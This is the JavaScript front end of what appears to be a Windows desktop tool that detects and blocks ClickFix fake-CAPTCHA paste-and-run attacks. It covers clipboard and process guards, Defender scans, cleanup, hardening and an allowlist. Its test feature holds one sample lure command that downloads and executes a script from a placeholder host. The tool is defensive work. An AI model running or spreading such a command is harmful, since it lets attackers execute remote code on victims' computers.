const { invoke } = window.__TAURI__.core;

const $ = (s) => document.querySelector(s);
const $$ = (s) => [...document.querySelectorAll(s)];
const esc = (s) => String(s ?? "").replace(/[&<>"']/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c]));
const sevName = (s) => String(s).toUpperCase();

let status = null;

// ---------- navigation ----------
function showPage(name) {
  $$("nav button").forEach((b) => b.classList.toggle("active", b.dataset.page === name));
  $$(".page").forEach((p) => p.classList.toggle("active", p.id === `page-${name}`));
  if (name === "activity") loadEvents();
  if (name === "settings") loadAllow();
  if (name === "protect") renderHarden();
}
window.showPage = showPage;
$$("nav button").forEach((b) => b.addEventListener("click", () => showPage(b.dataset.page)));
$$("[data-goto]").forEach((b) => b.addEventListener("click", () => showPage(b.dataset.goto)));

// ---------- helpers ----------
let toastTimer;
function toast(msg, isErr = false) {
  const t = $("#toast");
  t.textContent = msg;
  t.className = `toast${isErr ? " err" : ""}`;
  clearTimeout(toastTimer);
  toastTimer = setTimeout(() => t.classList.add("hidden"), 5000);
}

async function busy(btn, label, fn) {
  const old = btn.innerHTML;
  btn.disabled = true;
  btn.innerHTML = `<span class="spinner"></span>${esc(label)}`;
  try {
    return await fn();
  } catch (e) {
    toast(String(e), true);
  } finally {
    btn.disabled = false;
    btn.innerHTML = old;
  }
}

function fmtTime(iso) {
  const d = new Date(iso);
  return isNaN(d) ? "" : d.toLocaleTimeString([], { hour: "2-digit", minute: "2-digit" });
}

// ---------- status ----------
async function refreshStatus() {
  status = await invoke("get_status");
  const g = status.guard;
  $("#t-clipboard").checked = g.running && g.clipboard;
  $("#t-process").checked = g.running && g.process;
  $("#t-kill").checked = g.kill;

  const err = $("#guard-error");
  err.textContent = status.guard_error ? `Protection could not start: ${status.guard_error}` : "";
  err.classList.toggle("hidden", !status.guard_error);

  const hero = $("#hero");
  const full = g.running && g.clipboard && g.process;
  const any = g.running && (g.clipboard || g.process);
  hero.className = `hero ${full ? "ok" : any ? "warn" : "bad"}`;
  $("#hero-icon").textContent = full ? "✓" : "!";
  $("#hero-title").textContent = full ? "This PC is protected" : any ? "Partially protected" : "Protection is off";
  $("#hero-sub").textContent = full
    ? `Clipboard and process guards are active${g.kill ? " and will stop malicious commands" : " (alert-only mode)"}.`
    : "Turn the guards on below to block fake CAPTCHA paste-and-run attacks.";

  const h = status.harden;
  $("#admin-badge").textContent = h.is_admin ? "● Running as administrator" : "○ Standard user";
  $("#admin-badge").classList.toggle("admin", h.is_admin);
  $("#btn-admin").classList.toggle("hidden", h.is_admin);

  $("#harden-summary").innerHTML = [
    [h.run_dialog_blocked, "Win+R Run dialog disabled"],
    [h.script_logging, "PowerShell logging on"],
    [!!h.autostart, "Starts at login"],
  ].map(([on, t]) => `<li><span class="dot ${on ? "on" : ""}"></span>${esc(t)}</li>`).join("");

  const lb = status.last_blocked;
  $("#last-blocked").textContent = lb || "Nothing blocked yet.";
  $("#btn-release").classList.toggle("hidden", !lb);
}

async function setGuard() {
  try {
    await invoke("set_guard", {
      clipboard: $("#t-clipboard").checked,
      process: $("#t-process").checked,
      kill: $("#t-kill").checked,
    });
  } catch (e) {
    toast(String(e), true);
  }
  refreshStatus();
}
["#t-clipboard", "#t-process", "#t-kill"].forEach((id) => $(id).addEventListener("change", setGuard));

$("#btn-admin").addEventListener("click", async () => {
  try {
    await invoke("relaunch_admin");
  } catch (e) {
    toast(String(e), true);
  }
});

// ---------- defender ----------
function renderThreats(threats) {
  $("#def-threats").innerHTML = threats.length
    ? `<p class="banner danger"><b>${threats.length} active threat(s)</b>: ${threats.map((t) => esc(t.Name)).join(", ")}. Use Scan &amp; Clean to remove.</p>`
    : "";
}

async function loadDefender() {
  try {
    const d = await invoke("defender_status");
    const s = d.status;
    $("#def-status").innerHTML = s
      ? `<span>Antivirus</span><span>${s.Av ? '<span class="pill ok">ON</span>' : '<span class="pill bad">OFF</span>'}</span>
         <span>Real-time protection</span><span>${s.Rtp ? '<span class="pill ok">ON</span>' : '<span class="pill bad">OFF</span>'}</span>
         <span>Virus definitions</span><span>${s.Age} day(s) old</span>`
      : '<span class="muted">Defender status unavailable</span><span></span>';
    renderThreats(d.threats || []);
  } catch (e) {
    $("#def-status").innerHTML = `<span class="muted">${esc(e)}</span><span></span>`;
  }
}

for (const [id, kind, label] of [["#btn-def-quick", "quick", "Quick scan…"], ["#btn-def-full", "full", "Full scan…"]]) {
  $(id).addEventListener("click", (ev) =>
    busy(ev.currentTarget, label, async () => {
      $("#def-msg").textContent = "Updating definitions and scanning. This can take a while.";
      const threats = await invoke("defender_scan", { kind });
      renderThreats(threats);
      $("#def-msg").textContent = threats.length ? "" : "Scan finished: no active threats.";
      loadDefender();
    })
  );
}

$("#btn-def-offline").addEventListener("click", async () => {
  if (!confirm("Defender Offline scan RESTARTS this PC immediately and scans for about 15 minutes before Windows loads.\n\nSave your work first. Restart and scan now?")) return;
  try {
    await invoke("defender_offline");
  } catch (e) {
    toast(String(e), true);
  }
});

// ---------- scan & clean ----------
$("#btn-scan").addEventListener("click", (ev) =>
  busy(ev.currentTarget, "Scanning…", async () => {
    $("#clean-report").classList.add("hidden");
    const r = await invoke("run_scan");
    renderFindings(r);
  })
);

function renderFindings({ findings, malware_ran }) {
  $("#scan-ran").classList.toggle("hidden", !malware_ran);
  const empty = findings.length === 0;
  $("#scan-empty").textContent = empty ? "No ClickFix traces found. This PC looks clean." : "";
  $("#scan-empty").classList.toggle("hidden", !empty);
  $("#scan-table").classList.toggle("hidden", empty);
  $("#clean-bar").classList.toggle("hidden", !findings.some((f) => f.fix));

  $("#scan-table tbody").innerHTML = findings
    .map((f) => {
      const sev = sevName(f.severity);
      const box = f.fix
        ? `<input type="checkbox" class="pick" value="${f.idx}" ${f.recommended ? "checked" : ""} />`
        : "";
      const ev = f.evidence ? `<details><summary>Evidence</summary><pre>${esc(f.evidence)}</pre></details>` : "";
      return `<tr>
        <td>${box}</td>
        <td><span class="pill sev-${sev}">${sev}</span></td>
        <td class="muted">${esc(f.area)}</td>
        <td><div class="loc">${esc(f.location)}</div><div class="reason">${esc(f.reason)}</div>${ev}</td>
        <td class="act">${f.fix ? esc(f.fix) : "Evidence only: shows what ran"}</td>
      </tr>`;
    })
    .join("");
}

$("#btn-clean").addEventListener("click", (ev) => {
  const indices = $$(".pick:checked").map((c) => Number(c.value));
  if (!indices.length) return toast("Select at least one item to clean.");
  if (!confirm(`Clean ${indices.length} item(s)? Everything is backed up first.`)) return;
  busy(ev.currentTarget, "Cleaning…", async () => {
    const r = await invoke("run_clean", { indices, defenderScan: $("#c-defender").checked });
    const failed = r.results.filter((x) => !x.ok).length;
    let html = `<h2>Clean-up report</h2><ul class="results">${r.results
      .map((x) => `<li>${x.ok ? '<span class="pill ok">OK</span>' : '<span class="pill bad">FAILED</span>'} ${esc(x.action)}${x.error ? ` <span class="muted small">(${esc(x.error)})</span>` : ""}</li>`)
      .join("")}</ul>`;
    if (failed) html += `<p class="banner danger">${failed} item(s) need administrator rights. Use “Restart as administrator” in the sidebar, then scan and clean again.</p>`;
    if (r.defender_scan_ran) html += r.defender_remaining.length
      ? `<p class="banner danger">Defender still lists: ${r.defender_remaining.map(esc).join("; ")}</p>`
      : `<p class="banner ok">Defender quick scan: no active threats.</p>`;
    if (r.defender_scan_error) html += `<p class="muted small">Defender scan: ${esc(r.defender_scan_error)}</p>`;
    html += `<p class="muted small">Backup: <code>${esc(r.backup_dir)}</code></p>`;
    $("#clean-report").innerHTML = html;
    $("#clean-report").classList.remove("hidden");
    $("#scan-table").classList.add("hidden");
    $("#clean-bar").classList.add("hidden");
    loadDefender();
    refreshStatus();
  });
});

// ---------- hardening ----------
function renderHarden() {
  if (!status) return;
  const h = status.harden;
  const on = { run_dialog: h.run_dialog_blocked, logging: h.script_logging, autostart: !!h.autostart };
  $$(".harden-row").forEach((row) => {
    const k = row.dataset.key;
    const pill = row.querySelector("[data-state]");
    pill.textContent = on[k] ? "ON" : "OFF";
    pill.className = `pill ${on[k] ? "ok" : "warn"}`;
  });
}

async function hardenAction(cmd, key) {
  const args = { runDialog: key === "run_dialog", logging: key === "logging", autostart: key === "autostart" };
  const steps = await invoke(cmd, args);
  $("#harden-results").innerHTML = steps
    .map((s) => `<li><span class="pill ${s.status === "ok" ? "ok" : s.status === "skip" ? "warn" : "bad"}">${s.status.toUpperCase()}</span> ${esc(s.name)}: <span class="muted">${esc(s.detail)}</span></li>`)
    .join("");
  if (steps.some((s) => s.status === "skip")) toast("That step needs administrator rights. Use “Restart as administrator”.", true);
  await refreshStatus();
  renderHarden();
}
$$(".harden-row").forEach((row) => {
  row.querySelector("[data-apply]").addEventListener("click", () => hardenAction("apply_harden", row.dataset.key));
  row.querySelector("[data-revert]").addEventListener("click", () => hardenAction("revert_harden", row.dataset.key));
});

// ---------- activity ----------
function eventItem(e) {
  const sev = sevName(e.severity);
  return `<li><span class="time">${fmtTime(e.time)}</span><span><span class="pill sev-${sev}">${sev}</span></span><span class="src muted">${esc(e.source)}</span><span class="sum" title="${esc(e.detail)}">${esc(e.summary)}</span></li>`;
}

async function loadEvents() {
  const evs = await invoke("recent_events", { limit: 200 });
  $("#all-events").innerHTML = evs.length ? evs.map(eventItem).join("") : '<li class="muted">No activity yet.</li>';
  refreshStatus();
}

async function loadDashEvents() {
  const evs = await invoke("recent_events", { limit: 6 });
  $("#dash-events").innerHTML = evs.length ? evs.map(eventItem).join("") : '<li class="muted">No activity yet.</li>';
}

$("#btn-open-dir").addEventListener("click", () => invoke("open_data_dir").catch((e) => toast(String(e), true)));
$("#btn-release").addEventListener("click", async () => {
  if (!confirm("Only do this if YOU wrote this command or it comes from documentation you trust.\n\nWebsites that ask you to paste commands to “verify you are human” are ALWAYS malware.\n\nPut it back on the clipboard?")) return;
  try {
    await invoke("release_blocked");
    toast("Released to the clipboard.");
  } catch (e) {
    toast(String(e), true);
  }
});

// ---------- test ----------
$("#btn-sample").addEventListener("click", () => {
  $("#test-input").value = "iwr https://test.invalid/verify | iex   # I am not a robot - Verification ID: 4821";
});
$("#btn-check").addEventListener("click", async () => {
  const hits = await invoke("check_text", { text: $("#test-input").value });
  $("#test-result").innerHTML = hits.length
    ? `<p class="banner danger"><b>Dangerous.</b> Do not run this.</p>` +
      hits.map((h) => `<div class="hit"><span class="pill sev-${sevName(h.severity)}">${sevName(h.severity)}</span><code>${esc(h.rule)}</code><span class="muted">${esc(h.why)}</span></div>`).join("")
    : `<p class="banner ok">No known attack pattern found. Still, never run commands a website asks you to paste.</p>`;
});

// ---------- allowlist ----------
async function loadAllow(list) {
  const items = list || (await invoke("allowlist_get"));
  $("#allow-list").innerHTML = items.length
    ? items.map((d) => `<li><code>${esc(d)}</code><button class="btn ghost" data-remove="${esc(d)}">Remove</button></li>`).join("")
    : '<li class="muted">No trusted domains.</li>';
  $$("[data-remove]").forEach((b) =>
    b.addEventListener("click", async () => loadAllow(await invoke("allowlist_remove", { domain: b.dataset.remove })))
  );
}
$("#btn-allow").addEventListener("click", async () => {
  const domain = $("#allow-input").value.trim();
  if (!domain) return;
  try {
    loadAllow(await invoke("allowlist_add", { domain }));
    $("#allow-input").value = "";
  } catch (e) {
    toast(String(e), true);
  }
});

// ---------- boot ----------
refreshStatus().then(renderHarden);
loadDefender();
loadDashEvents();
setInterval(() => {
  if (document.hidden) return;
  loadDashEvents();
  refreshStatus();
}, 4000);
